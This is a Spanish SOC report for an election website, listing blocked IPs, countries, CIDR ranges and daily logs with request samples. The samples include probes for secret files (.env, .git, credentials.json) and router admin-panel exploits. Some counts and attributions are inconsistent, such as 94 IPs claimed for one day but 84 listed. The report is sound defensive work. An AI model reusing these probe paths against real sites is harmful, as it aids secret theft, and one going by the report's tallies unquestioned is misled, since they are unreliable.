# Informe de Ataques y Auditoría de Seguridad (SOC 24h) — Elecciones 29N

- **Última actualización de auditoría (Ciclo 24h)**: `2026-11-28 00:30:19 CET`
- **Total IPs Atacantes Identificadas y Bloqueadas**: **1300 IPs únicas** + **7 subredes CIDR de escaneo masivo** (`5794` peticiones maliciosas interceptadas)
- **Estado del Sistema**: **SECURIZADO** — Bloqueo activo en capa de red (`iptables` cadenas `DOCKER-USER` e `INPUT` -> `BLOCKLIST_29N`) y en capa de aplicación (`/etc/nginx/conf.d/00_blocklist_ips.conf` + reglas anti-exploit en `29n_elecciones.conf`).
- **Panel Web Público en Vivo**: Disponible en `/secure` (`frontend/secure.html`), alimentado por `frontend/data/soc_public.json`.

---

## 1. Resumen por Tipo de Ataque

| Tipo de Ataque | IPs Únicas | Peticiones Interceptadas | Mitigación Aplicada |
| :--- | :---: | :---: | :--- |
| **Escaneo Directo a IP / Sondeo de Host (HTTP 444/400)** | 515 | 804 | Drop en Firewall (`BLOCKLIST_29N`) + Cierre TCP `444` en Nginx |
| **Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots)** | 222 | 418 | Drop en Firewall (`BLOCKLIST_29N`) + Cierre TCP `444` en Nginx |
| **Fuzzing TLS / Handshake Corrupto (HTTP 400)** | 207 | 577 | Drop en Firewall (`BLOCKLIST_29N`) + Cierre TCP `444` en Nginx |
| **Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP)** | 151 | 494 | Drop en Firewall (`BLOCKLIST_29N`) + Cierre TCP `444` en Nginx |
| **Explotación CMS / WordPress (wp-login, xmlrpc)** | 62 | 122 | Drop en Firewall (`BLOCKLIST_29N`) + Cierre TCP `444` en Nginx |
| **Robo de Secretos / Repositorios (.env, .git, .kube)** | 56 | 2781 | Drop en Firewall (`BLOCKLIST_29N`) + Cierre TCP `444` en Nginx |
| **Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB)** | 52 | 490 | Drop en Firewall (`BLOCKLIST_29N`) + Cierre TCP `444` en Nginx |
| **Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND)** | 35 | 108 | Drop en Firewall (`BLOCKLIST_29N`) + Cierre TCP `444` en Nginx |

---

## 2. Resumen de Ataques por País de Origen

| País de Origen | IPs Atacantes | % sobre el Total |
| :--- | :---: | :---: |
| **United States** | 475 | 36.5% |
| **United Kingdom** | 221 | 17.0% |
| **The Netherlands** | 109 | 8.4% |
| **Germany** | 95 | 7.3% |
| **France** | 44 | 3.4% |
| **Belgium** | 43 | 3.3% |
| **China** | 35 | 2.7% |
| **Netherlands** | 22 | 1.7% |
| **Hong Kong** | 20 | 1.5% |
| **Singapore** | 17 | 1.3% |
| **Brazil** | 15 | 1.2% |
| **Canada** | 13 | 1.0% |
| **India** | 13 | 1.0% |
| **Poland** | 12 | 0.9% |
| **Russia** | 11 | 0.8% |
| **Sweden** | 9 | 0.7% |
| **Argentina** | 9 | 0.7% |
| **Pakistan** | 8 | 0.6% |
| **Indonesia** | 8 | 0.6% |
| **South Korea** | 8 | 0.6% |
| **Switzerland** | 6 | 0.5% |
| **Spain** | 6 | 0.5% |
| **Bangladesh** | 6 | 0.5% |
| **Japan** | 6 | 0.5% |
| **South Africa** | 5 | 0.4% |
| **Malaysia** | 5 | 0.4% |
| **Slovenia** | 4 | 0.3% |
| **Taiwan** | 4 | 0.3% |
| **Mozambique** | 4 | 0.3% |
| **Finland** | 3 | 0.2% |
| **Romania** | 3 | 0.2% |
| **Türkiye** | 3 | 0.2% |
| **Mexico** | 3 | 0.2% |
| **Venezuela** | 3 | 0.2% |
| **Israel** | 2 | 0.2% |
| **United Arab Emirates** | 2 | 0.2% |
| **Bulgaria** | 2 | 0.2% |
| **Italy** | 2 | 0.2% |
| **Seychelles** | 2 | 0.2% |
| **Ukraine** | 2 | 0.2% |
| **Philippines** | 2 | 0.2% |
| **Uzbekistan** | 2 | 0.2% |
| **Andorra** | 2 | 0.2% |
| **Australia** | 2 | 0.2% |
| **Kazakhstan** | 1 | 0.1% |
| **Qatar** | 1 | 0.1% |
| **Norway** | 1 | 0.1% |
| **Chile** | 1 | 0.1% |
| **Serbia** | 1 | 0.1% |
| **Costa Rica** | 1 | 0.1% |
| **Czechia** | 1 | 0.1% |
| **Croatia** | 1 | 0.1% |
| **Latvia** | 1 | 0.1% |
| **Colombia** | 1 | 0.1% |
| **Burkina Faso** | 1 | 0.1% |
| **Iraq** | 1 | 0.1% |
| **Trinidad and Tobago** | 1 | 0.1% |
| **Oman** | 1 | 0.1% |
| **Algeria** | 1 | 0.1% |
| **Nepal** | 1 | 0.1% |
| **Palestine** | 1 | 0.1% |
| **Tunisia** | 1 | 0.1% |
| **Barbados** | 1 | 0.1% |
| **Turkey** | 1 | 0.1% |
| **Lithuania** | 1 | 0.1% |
| **Puerto Rico** | 1 | 0.1% |
| **Vietnam** | 1 | 0.1% |
| **Moldova** | 1 | 0.1% |
| **Iran** | 1 | 0.1% |
| **Thailand** | 1 | 0.1% |
| **Peru** | 1 | 0.1% |
| **Denmark** | 1 | 0.1% |
| **Myanmar** | 1 | 0.1% |
| **Mauritania** | 1 | 0.1% |
| **Honduras** | 1 | 0.1% |
| **Luxembourg** | 1 | 0.1% |

---

## 3. Subredes CIDR Bloqueadas por Reincidencia Masiva

| Subred CIDR | País / Red | Motivo del Bloqueo de Rango Completo |
| :--- | :--- | :--- |
| `45.138.12.0/24` | Países Bajos / Rusia (Hosting) | Escaneo coordinado rotando IPs buscando /.env, /.git/config y /.svn |
| `89.248.171.0/24` | Países Bajos (Quasi Networks) | Escaneo masivo de puertos y fuzzing HTTP 400 |
| `89.248.172.0/24` | Países Bajos (Quasi Networks) | Escaneo masivo de vulnerabilidades (.11, .33) |
| `89.248.173.0/24` | Países Bajos (Quasi Networks) | Sondeo automatizado distribuido (.160, .161) |
| `198.235.24.0/24` | Estados Unidos (Censys / Scanners) | Inyección de handshakes TLS malformados (.143, .251) |
| `91.92.40.0/24` | Bulgaria (Hosting malicioso) | Sondeo continuo mediante POST / y escaneo de paneles (.12, .236) |
| `35.210.0.0/16` | Francia / Bélgica (GCP Botnet) | Inyección de protocolos binarios NTLMSSP, admin.$cmd (MongoDB) y TLS corrupto |

---

## 4. Registro Detallado de Ataques por Día (País, IP y Tipo de Ataque)

### 🛡️ Día 2026-11-28 (1 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | Luxembourg (Bissen) | `107.189.30.98` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-28 00:04:54` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-27 (12 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | Germany (Frankfurt am Main) | `130.12.182.52` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-27 21:57:52` | 126 | `GET /.env HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 2 | Indonesia (Indramayu) | `103.158.121.97` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-27 23:25:51` | 2 | `GET /admin/config.php HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 3 | United States (Columbus) | `18.116.101.220` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-27 22:55:13` | 2 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | Romania (Bucharest) | `185.100.87.136` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-27 23:32:23` | 1 | `GET /images/transparentpix.gif HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | Pakistan (Karachi) | `153.117.55.85` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-27 22:53:48` | 1 | `GET /boaform/admin/formLogin?username=adminis...` | Bloqueado (`DROP` + `444`) |
| 6 | United States (Ashburn) | `172.239.158.218` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-27 22:28:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | Honduras (San Pedro Sula) | `45.190.184.35` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-27 21:57:41` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 8 | United States (Ashburn) | `98.89.3.48` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-27 21:45:42` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | United States (Ashburn) | `3.85.167.23` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-27 21:45:28` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | United States (Ashburn) | `54.167.110.220` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-27 21:45:15` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 11 | United States (Mountain View) | `142.250.32.66` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-27 21:38:31` | 1 | `GET /web/login?redirect=%2Fodoo%3F HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 12 | China (Wenquan) | `117.27.135.87` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-27 21:20:31` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-26 (94 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | France (Vélizy-Villacoublay) | `185.177.72.9` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-26 16:46:32` | 804 | `GET /wp-json/gravitysmtp/v1/tests/mock-data?p...` | Bloqueado (`DROP` + `444`) |
| 2 | Germany (Frankfurt am Main) | `207.154.231.159` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 04:30:09` | 132 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 3 | The Netherlands (Amsterdam) | `91.92.47.94` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-26 06:28:44` | 85 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | The Netherlands (Amsterdam) | `91.92.47.95` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-26 06:28:45` | 33 | `GET /aws/credentials.json HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | The Netherlands (Amsterdam) | `91.92.47.96` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-26 06:28:45` | 32 | `GET /credentials.json HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 6 | The Netherlands (Amsterdam) | `91.92.47.97` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-26 06:28:45` | 30 | `GET /google-credentials.json HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | United States (Cedar Knolls) | `97.107.131.17` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 07:23:05` | 18 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 8 | The Netherlands (Amsterdam) | `45.156.128.167` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 15:56:52` | 12 | `GET /admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | United States (Reston) | `152.32.151.39` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-26 19:06:35` | 11 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | France (Massy) | `216.180.246.142` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 04:32:45` | 11 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 11 | The Netherlands (Amsterdam) | `45.156.128.166` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 15:56:33` | 10 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 12 | The Netherlands (Amsterdam) | `45.156.87.37` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-26 02:35:00` | 10 | `GET /.git/HEAD HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 13 | The Netherlands (Amsterdam) | `45.156.128.165` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 15:56:30` | 9 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | United States (Ashburn) | `98.80.4.1` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 02:09:05` | 9 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | The Netherlands (Amsterdam) | `45.156.128.164` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 15:57:13` | 8 | `GET /xmldata?item=all HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | United States (Ann Arbor) | `66.132.159.135` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 05:45:53` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 17 | Poland (Ożarów) | `193.111.117.34` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 18:56:00` | 5 | `\x16\x03\x01\x00L\x01\x00\x00H\x03\x03\x00\x0...` | Bloqueado (`DROP` + `444`) |
| 18 | United States (Ann Arbor) | `66.132.159.93` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 07:27:12` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | The Netherlands (Amsterdam) | `45.140.222.173` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 17:43:01` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 20 | Germany (Frankfurt am Main) | `46.101.192.188` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 16:55:36` | 4 | `GET /@id/__vite-browser-external:%60)%3B%7D%7...` | Bloqueado (`DROP` + `444`) |
| 21 | Israel (Tel Aviv) | `20.217.192.163` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-26 12:10:58` | 4 | `GET /wp-content/plugins/hellopress/wp_fileman...` | Bloqueado (`DROP` + `444`) |
| 22 | Canada (Toronto) | `147.182.154.58` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 10:57:53` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 23 | Belgium (Brussels) | `35.206.176.149` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-26 09:27:26` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 24 | United States (Santa Clara) | `137.184.85.24` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 03:16:24` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 25 | United States (Ann Arbor) | `66.132.159.120` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 00:46:50` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 26 | The Netherlands (Eygelshoven) | `45.74.28.165` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 18:47:17` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 27 | Germany (Frankfurt am Main) | `2.26.252.162` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 18:33:30` | 2 | `\x16\x03\x01\x00\xE4\x01\x00\x00\xE0\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 28 | France (Gravelines) | `85.217.140.11` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 14:16:41` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 29 | Malaysia (Kuala Lumpur) | `47.250.51.32` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 13:48:50` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 30 | The Netherlands (Eygelshoven) | `45.74.28.194` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 12:12:38` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | United States (Los Angeles) | `172.236.228.39` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 11:53:44` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 32 | United States (Pleasanton) | `199.165.159.129` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 11:45:31` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 33 | Seychelles (Victoria) | `185.231.32.34` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 09:35:37` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | The Netherlands (Amsterdam) | `45.156.128.201` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 06:24:46` | 2 | `GET /solr/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 35 | United States (New York) | `179.254.92.3` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-26 05:29:26` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 36 | Germany (Frankfurt am Main) | `104.234.112.202` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 04:13:53` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 37 | United States (Los Angeles) | `172.236.228.86` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 03:01:53` | 2 | `\x16\x03\x01\x01` | Bloqueado (`DROP` + `444`) |
| 38 | United States (Broomfield) | `201.79.119.66` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 02:12:03` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 39 | United States (Santa Clara) | `164.92.68.43` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 02:10:01` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 40 | Germany (Berlin) | `194.187.176.254` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 18:58:43` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 41 | United States (North Bergen) | `167.172.136.179` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 18:29:31` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 42 | United States (Phoenix) | `20.163.35.245` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 17:14:53` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 43 | United States (Santa Clara) | `205.210.31.234` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 16:53:13` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 44 | United States (Santa Clara) | `205.210.31.36` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 16:42:04` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 45 | United Kingdom (London) | `213.166.84.42` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 16:10:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 46 | United Kingdom (City of London) | `193.176.29.2` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 16:10:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 47 | United Kingdom (City of London) | `193.32.209.239` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 16:10:26` | 1 | `OPTIONS * RTSP/1.0` | Bloqueado (`DROP` + `444`) |
| 48 | Pakistan (Karachi) | `153.117.38.204` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 15:59:06` | 1 | `GET /setup.cgi?next_file=netgear.cfg&todo=sys...` | Bloqueado (`DROP` + `444`) |
| 49 | Argentina (Comodoro Rivadavia) | `200.69.63.133` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 15:41:36` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 50 | Belgium (Brussels) | `207.175.58.113` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 14:18:55` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | United States (Ashburn) | `44.211.172.197` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:48:17` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | United States (Ashburn) | `3.89.140.75` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:48:10` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | United States (Ashburn) | `54.87.16.217` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:47:45` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 54 | United States (Ashburn) | `100.58.93.206` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:46:34` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 55 | United Kingdom (Swansea) | `193.8.186.29` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:45:43` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 56 | United States (San Antonio) | `52.248.41.215` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:41:23` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 57 | Canada (Montreal) | `3.98.168.45` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:25:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | Germany (Frankfurt am Main) | `151.243.11.145` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:02:02` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 59 | Germany (Frankfurt am Main) | `151.243.11.146` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 13:01:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 60 | Germany (Frankfurt am Main) | `20.79.216.153` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 12:54:28` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | Spain (Sanlúcar de Barrameda) | `89.39.32.152` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 12:35:26` | 1 | `HEAD / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 62 | France (Gravelines) | `91.231.89.243` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 12:24:47` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 63 | France (Gravelines) | `91.231.89.142` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 12:24:43` | 1 | `\x16\x03\x03\x02'\x01\x00\x02\x5C\x03\x03-\x1...` | Bloqueado (`DROP` + `444`) |
| 64 | The Netherlands (Amsterdam) | `45.156.87.168` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 12:17:57` | 1 | `\x05\x02\x00\x02` | Bloqueado (`DROP` + `444`) |
| 65 | United States (San Antonio) | `20.65.169.148` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 11:52:14` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 66 | Mozambique (Maputo) | `197.158.14.153` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 11:04:43` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 67 | United States (Denver) | `70.39.116.196` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 11:04:41` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | United States (San Antonio) | `40.124.84.48` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-26 10:52:22` | 1 | `GET /portal/redlion HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 69 | China (Zhengzhou) | `182.127.153.166` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 10:22:59` | 1 | `GET /setup.cgi?next_file=netgear.cfg&todo=sys...` | Bloqueado (`DROP` + `444`) |
| 70 | United States (Boydton) | `57.152.35.71` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 10:00:42` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 71 | United States (Minkler) | `47.88.78.6` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 09:30:42` | 1 | `GET /static/admin/javascript/hetong.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 72 | United States (Santa Clara) | `47.254.74.59` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 09:30:41` | 1 | `GET /Public/home/js/check.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 73 | United States (Minkler) | `47.254.16.187` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 09:30:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 74 | United States (Des Moines) | `20.29.59.58` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-26 09:25:37` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 75 | United Kingdom (City of London) | `31.14.254.3` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 08:08:33` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 76 | United Kingdom (City of London) | `31.14.254.56` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 08:08:33` | 1 | `\x00\x0E8\xBB%\x0B\xB9\xA1\xE8]\xD0\x00\x00\x...` | Bloqueado (`DROP` + `444`) |
| 77 | United Kingdom (City of London) | `89.37.172.138` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 08:08:33` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 78 | United Kingdom (City of London) | `31.14.254.32` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 08:08:33` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 79 | United Kingdom (City of London) | `81.19.219.200` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 08:08:33` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x03j...` | Bloqueado (`DROP` + `444`) |
| 80 | United Kingdom (City of London) | `5.226.140.34` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 08:08:33` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 81 | Germany (Frankfurt am Main) | `69.5.169.83` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 08:08:14` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 82 | United States (Cazadero) | `216.218.206.66` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-26 07:50:09` | 1 | `\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\xBA\x9...` | Bloqueado (`DROP` + `444`) |
| 83 | United States (Los Angeles) | `45.156.131.22` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 07:36:44` | 1 | `GET /solr/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 84 | United States (Los Angeles) | `45.156.131.24` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-26 07:36:37` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
